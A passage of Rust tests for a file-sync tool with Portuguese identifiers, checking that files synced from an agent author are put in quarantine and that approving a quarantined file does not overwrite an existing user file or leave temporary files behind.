        tipo_op: "upsert".into(),
        contexto_causal: json!({ "hlc_anterior": hlc1, "device_anterior": "dev-remoto" }),
        payload: json!({
            "arquivo_uuid": uuid,
            "caminho_relativo": "itens/proj/script.py",
            "tamanho_bytes": dados.len(),
            "sha256_total": sha_hex(dados),
            "chunks": chunks,
            "executavel": false,
            "device_id": "dev-remoto",
        }),
        autor: Autor {
            tipo: "agente".into(),
            id: String::new(),
            handle: "@bot".into(),
            tag: "1111".into(),
        },
        assinatura: None,
        origem: "remoto".into(),
        criado_em: db::agora(),
    };
    aplicar_op_remota_com_opcoes(
        &c.conn,
        &op_agente_vazio,
        &c.dev,
        agora_ms() + 60_000,
        Some(&c.pasta_workspace),
        &OpcoesAplicacao::default(),
        None,
    )
    .unwrap();
    let arq2 = arquivos::buscar_por_uuid(&c.conn, uuid).unwrap().unwrap();
    assert_eq!(arq2.estado_local, "quarentena");
    assert_eq!(arq2.origem_dono_id.as_deref(), Some("agente-terceiro"));
}

#[test]
fn aprovar_promocao_atomica_nao_deixa_tmp_quando_destino_existe() {
    let c = cenario_aprovacao();
    std::fs::create_dir_all(c.workspace.join("itens/proj")).unwrap();
    let alvo = c.workspace.join("itens/proj/rodar.sh");
    std::fs::write(&alvo, b"arquivo ja existente do usuario").unwrap();

    let err = aprovar(&c, &c.pedido).unwrap_err();
    assert!(err.contains("sobrescrever"), "{err}");
    assert_eq!(std::fs::read(&alvo).unwrap(), b"arquivo ja existente do usuario");
    assert!(caminho_qbin(&c.raiz, &c.pedido.arquivo_uuid).exists(), "qbin preservado");
    let extras: Vec<_> = std::fs::read_dir(c.workspace.join("itens/proj"))
        .unwrap()
        .flatten()
        .filter(|e| e.file_name().to_string_lossy().starts_with(".atelier-quarentena-"))
        .collect();
    assert!(extras.is_empty(), "nenhum .tmp pode sobrar na bancada: {extras:?}");
}
